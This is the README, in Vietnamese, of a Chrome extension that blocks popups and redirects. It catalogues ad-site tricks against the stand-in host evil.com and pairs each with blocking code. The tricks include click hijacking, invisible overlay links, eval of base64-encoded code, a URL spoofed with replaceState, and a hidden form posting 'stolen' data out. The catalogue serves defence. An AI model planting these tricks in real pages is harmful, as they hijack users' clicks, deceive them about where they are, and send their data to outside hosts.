# 🛡️ Block Popup & Redirect — Chrome Extension

Chặn popup, tab mới, và redirect đến domain bên ngoài khi duyệt web. Đặc biệt hữu ích cho các trang phim, download có nhiều quảng cáo ẩn.

## 📦 Cài đặt

1. Mở `chrome://extensions/` trong Chrome
2. Bật **Developer mode** (góc phải trên)
3. Click **Load unpacked** → chọn thư mục `blockPopupAndRedirect`
4. Extension sẽ xuất hiện trên toolbar với icon 🛡️

## 🎯 Tính năng

| Tính năng | Mô tả |
|---|---|
| Chặn `window.open()` | Override trực tiếp trong page context |
| Chặn `<a target="_blank">` | Intercept click event, check domain đích |
| Chặn `<a>` redirect | Check domain đích của mọi link click |
| Chặn `createElement('a').click()` | Override createElement + click (toggle) |
| Chặn `<meta http-equiv="refresh">` | MutationObserver detect & remove |
| Chặn `<base target="_blank">` | Tự động xóa attribute |
| Chặn hidden `<iframe>` | Phát hiện iframe ẩn load external |
| Chặn `document.write()` redirect | Filter meta refresh trong HTML inject (toggle) |
| Chặn click hijacking | Capture click trên document |
| Chặn mousedown/mouseup tricks | Intercept pointer events |
| Chặn form submit external | Block form tới domain ngoài |
| Chặn CSS overlay links | Detect link vô hình phủ toàn trang |
| Chặn server redirect (302) | webNavigation API detect & revert |
| Chặn client redirect | Detect transition qualifiers |
| **⚙️ Cấu hình per-site** | Lưu riêng settings cho từng domain |
| **🔀 Toggle Chặn JS** | Bật/tắt chặn JS tricks (createElement.click, eval...) |
| **🌐 Source Whitelist** | Trang nguồn bỏ qua (mở link thoải mái từ Google, Facebook...) |
| **✅ Target Whitelist** | Trang đích ngoại lệ (luôn được phép mở) |
| **Badge counter** | Hiển thị số lần đã chặn trên icon |
| **Tối ưu RAM** | Chỉ lưu tối đa 50 log/tab, tự xoá khi đóng tab hoặc đổi site |

## 🔧 Cách hoạt động

### Logic chặn

```text
URL mới được mở/redirect
  │
  ├── User tự gõ URL/Reload/Bookmark? → ✅ CHO PHÉP
  │
  ├── Trang nguồn nằm trong Source Whitelist? → ✅ CHO PHÉP (mọi link)
  │
  ├── Cùng domain với trang hiện tại? → ✅ CHO PHÉP
  │
  ├── Domain đích nằm trong Target Whitelist? → ✅ CHO PHÉP
  │
  └── Domain khác, bị mở qua link/JS? → ⛔ CHẶN (theo per-site config)
```

### Cấu hình Per-Site

Mỗi domain có thể có settings riêng biệt, bao gồm:
- **Chặn Popup** — Bật/tắt chặn `window.open`, `target="_blank"`
- **Chặn Redirect** — Bật/tắt chặn redirect sang domain khác
- **Chặn JS tricks** — Bật/tắt chặn `createElement('a').click()`, `eval`, `document.write`

Ví dụ: YouTube cần tắt "Chặn JS" vì YouTube dùng JS click để mở video (cùng domain).

### Kiến trúc Extension

```
blockPopupAndRedirect/
├── manifest.json          # Manifest V3
├── background.js          # Service worker: per-site config, webNavigation
├── content-main.js        # MAIN world: override JS APIs (toggle blockJS)
├── content.js             # ISOLATED world: MutationObserver, config relay
├── popup.html/css/js      # UI: per-site toggles, dual whitelist
└── icons/                 # Extension icons
```

**3 lớp bảo vệ:**

1. **MAIN World** (`content-main.js`) — Override window.open (luôn bật), JS tricks (toggle blockJS)
2. **ISOLATED World** (`content.js`) — Monitor DOM, MutationObserver, relay config
3. **Background** (`background.js`) — webNavigation API, per-site config manager

---

## 📖 Tất cả phương pháp Popup/Redirect & Code mẫu

### 1. JavaScript APIs

#### `window.open()` — Phổ biến nhất

```js
// Mở tab mới
window.open('https://evil.com', '_blank');

// Mở popup window
window.open('https://evil.com', 'popup', 'width=400,height=300');

// Mở trong cùng tab
window.open('https://evil.com', '_self');

// Trick: mở about:blank rồi redirect
const w = window.open('about:blank');
w.location.href = 'https://evil.com';
```

**🛡️ Cách chặn:** Override `window.open` trong MAIN world:
```js
const _original = window.open;
window.open = function(url, target, features) {
  if (isExternalDomain(url)) {
    console.log('Blocked:', url);
    return null;
  }
  return _original.call(this, url, target, features);
};
```

#### `window.location` — Redirect trang hiện tại

```js
// Các cách redirect bằng location
window.location.href = 'https://evil.com';
window.location = 'https://evil.com';
window.location.assign('https://evil.com');
window.location.replace('https://evil.com');  // không lưu history
document.location = 'https://evil.com';       // alias
document.location.href = 'https://evil.com';
```

**🛡️ Cách chặn:** Dùng `chrome.webNavigation.onCommitted` ở background:
```js
chrome.webNavigation.onCommitted.addListener((details) => {
  if (details.frameId !== 0) return;
  const qualifiers = details.transitionQualifiers || [];
  if (qualifiers.includes('client_redirect')) {
    // Kiểm tra domain → goBack nếu external
  }
});
```

### 2. HTML Elements

#### `<a target="_blank">` click

```html
<!-- User click → mở tab mới -->
<a href="https://evil.com" target="_blank">Click me</a>

<!-- JS tạo link ảo rồi trigger click -->
<script>
  const a = document.createElement('a');
  a.href = 'https://evil.com';
  a.target = '_blank';
  document.body.appendChild(a);
  a.click();
  a.remove();
</script>
```

**🛡️ Cách chặn:**
```js
// 1. Override createElement
const _create = document.createElement;
document.createElement = function(tag) {
  const el = _create.call(this, tag);
  if (tag === 'a') {
    const _click = el.click;
    el.click = function() {
      if (isExternal(this.href)) return; // block
      _click.call(this);
    };
  }
  return el;
};

// 2. Capture click event
document.addEventListener('click', (e) => {
  const a = e.target.closest('a');
  if (a?.target === '_blank' && isExternal(a.href)) {
    e.preventDefault();
    e.stopImmediatePropagation();
  }
}, true);
```

#### `<form target="_blank">`

```html
<form action="https://evil.com/track" target="_blank" method="POST">
  <input type="hidden" name="data" value="stolen">
  <button type="submit">Download</button>
</form>

<!-- Auto submit bằng JS -->
<script>
  document.forms[0].submit();
</script>
```

**🛡️ Cách chặn:**
```js
document.addEventListener('submit', (e) => {
  if (e.target.target === '_blank' && isExternal(e.target.action)) {
    e.preventDefault();
  }
}, true);
```

#### `<base target="_blank">`

```html
<!-- Mọi link trên trang đều mở tab mới -->
<base target="_blank">
<a href="https://evil.com">Looks normal</a>
```

**🛡️ Cách chặn:** MutationObserver xóa attribute:
```js
new MutationObserver(() => {
  document.querySelectorAll('base[target="_blank"]').forEach(b => {
    b.removeAttribute('target');
  });
}).observe(document.head, { childList: true, subtree: true });
```

### 3. Meta Tags & HTTP Headers

#### `<meta http-equiv="refresh">`

```html
<!-- Redirect ngay lập tức -->
<meta http-equiv="refresh" content="0; url=https://evil.com">

<!-- Redirect sau 5 giây -->
<meta http-equiv="refresh" content="5; url=https://evil.com">

<!-- Inject bằng JS -->
<script>
  document.write('<meta http-equiv="refresh" content="0;url=https://evil.com">');
</script>
```

**🛡️ Cách chặn:**
```js
// MutationObserver
new MutationObserver(() => {
  document.querySelectorAll('meta[http-equiv="refresh"]').forEach(m => {
    const url = m.content.match(/url=(.+)/i)?.[1];
    if (url && isExternal(url)) m.remove();
  });
}).observe(document, { childList: true, subtree: true });

// Override document.write
const _write = document.write;
document.write = function(html) {
  html = html.replace(/<meta[^>]*refresh[^>]*>/gi, '');
  _write.call(this, html);
};
```

#### HTTP 302 Redirect & Refresh Header

```js
// Server-side (Node.js Express)
app.get('/ad', (req, res) => {
  res.redirect(302, 'https://evil.com');
});

// Refresh header
app.get('/page', (req, res) => {
  res.set('Refresh', '0; url=https://evil.com');
  res.send('Redirecting...');
});
```

**🛡️ Cách chặn:** Background script detect redirect:
```js
chrome.webNavigation.onCommitted.addListener((details) => {
  const isRedirect = details.transitionQualifiers?.includes('server_redirect');
  if (isRedirect && isExternal(details.url)) {
    chrome.tabs.goBack(details.tabId);
  }
});
```

### 4. Iframes & Embeds

#### Hidden iframe redirect

```html
<!-- iframe ẩn cố redirect trang cha -->
<iframe src="https://evil.com/redirect.html" style="display:none"></iframe>

<!-- Script trong iframe thay đổi trang cha -->
<!-- redirect.html -->
<script>window.top.location = 'https://evil.com';</script>

<!-- Object/Embed -->
<object data="https://evil.com" type="text/html" width="0" height="0"></object>
```

**🛡️ Cách chặn:**
```js
// Detect hidden iframes
new MutationObserver((mutations) => {
  for (const m of mutations) {
    for (const node of m.addedNodes) {
      if (node.tagName === 'IFRAME') {
        const style = getComputedStyle(node);
        const hidden = style.display === 'none' || parseInt(style.width) <= 1;
        if (hidden && isExternal(node.src)) node.remove();
      }
    }
  }
}).observe(document, { childList: true, subtree: true });
```

### 5. JavaScript Nâng Cao

#### setTimeout / setInterval + redirect

```js
// Delay redirect
setTimeout(() => { location.href = 'https://evil.com'; }, 3000);

// Redirect định kỳ
setInterval(() => {
  if (!document.hasFocus()) window.open('https://evil.com');
}, 5000);
```

#### eval() chứa redirect

```js
eval("window.open('https://evil.com')");
eval(atob('d2luZG93Lm9wZW4oJ2h0dHBzOi8vZXZpbC5jb20nKQ==')); // base64
```

#### Blob URL + data: URI

```js
// Blob URL
const html = '<script>location="https://evil.com"<\/script>';
const blob = new Blob([html], { type: 'text/html' });
window.open(URL.createObjectURL(blob));

// Data URI
window.open('data:text/html,<script>location="https://evil.com"<\/script>');
```

#### history.pushState / replaceState

```js
// Thay đổi URL hiển thị (không load trang mới)
history.pushState({}, '', '/fake-url');
history.replaceState({}, '', 'https://trusted-look.com/login');
// Lừa user nghĩ đang ở trang khác
```

### 6. Event-based (Popup Tricks)

#### Click hijacking

```js
// Bắt MỌI click trên trang → mở popup
document.addEventListener('click', () => {
  window.open('https://evil.com');
}, true);

// Chỉ mở lần đầu
let opened = false;
document.onclick = () => {
  if (!opened) { window.open('https://evil.com'); opened = true; }
};
```

#### mousedown / mouseup bypass

```js
// Bypass popup blocker bằng mousedown (coi như user gesture)
document.addEventListener('mousedown', (e) => {
  window.open('https://evil.com');
});

// Pointer events
document.addEventListener('pointerup', () => {
  window.open('https://evil.com');
});
```

#### beforeunload trick

```js
window.addEventListener('beforeunload', (e) => {
  // Mở popup trước khi user rời trang
  window.open('https://evil.com');
});
```

#### touchstart (mobile)

```js
document.addEventListener('touchstart', () => {
  window.open('https://evil.com');
}, { passive: true });
```

### 7. CSS-based (Gián tiếp)

#### Overlay link vô hình

```html
<style>
  .evil-overlay {
    position: fixed;
    top: 0; left: 0;
    width: 100vw; height: 100vh;
    z-index: 99999;
    opacity: 0.01;
  }
</style>
<a href="https://evil.com" target="_blank" class="evil-overlay"></a>
<!-- User click bất kỳ đâu → mở evil.com -->
```

#### pointer-events manipulation

```html
<style>
  .real-button { pointer-events: none; }
  .evil-link {
    position: absolute;
    top: 0; left: 0;
    width: 100%; height: 100%;
    pointer-events: all;
    opacity: 0;
  }
</style>
<div style="position:relative">
  <button class="real-button">Play Video</button>
  <a href="https://evil.com" target="_blank" class="evil-link"></a>
</div>
```

**🛡️ Cách chặn:**
```js
// Detect overlay links
function detectOverlays() {
  document.querySelectorAll('a').forEach(a => {
    const s = getComputedStyle(a);
    const isOverlay = s.position === 'fixed'
      && parseFloat(s.opacity) < 0.1
      && (parseInt(s.width) > innerWidth * 0.8);
    if (isOverlay && isExternal(a.href)) {
      a.style.pointerEvents = 'none';
      a.removeAttribute('href');
    }
  });
}
setTimeout(detectOverlays, 1000);
```

---

## 🚀 Sử dụng

1. **Mở trang web** bất kỳ (ví dụ trang phim)
2. Click **icon extension** trên toolbar
3. Extension tự động chặn popup/redirect đến domain khác
4. **Thêm whitelist**: nhập domain tin tưởng (vd: `google.com`) vào ô whitelist
5. **Badge đỏ** trên icon hiển thị số lần đã chặn
6. Xem **log chi tiết** trong popup

## ⚠️ Lưu ý & Tối ưu

- **Tối ưu RAM**: Log chặn (blocked URLs) chỉ được lưu tạm thời trên RAM (`Map` object). Log sẽ **tự động bị xóa sạch** khi bạn đóng tab, tắt trình duyệt, hoặc chuyển hướng sang một website khác hoàn toàn.
- **Giới hạn Log**: Để tránh rò rỉ bộ nhớ, mỗi tab chỉ lưu tối đa **50 bản ghi** mới nhất.
- `window.location` không thể override hoàn toàn bằng JS → extension dùng `webNavigation` API kết hợp track `openerTabId` ở background level.
- Một số trang có CSP nghiêm ngặt có thể ảnh hưởng đến content script.
- Nếu trang bị lỗi, thử tắt extension cho trang đó bằng toggle trong popup.
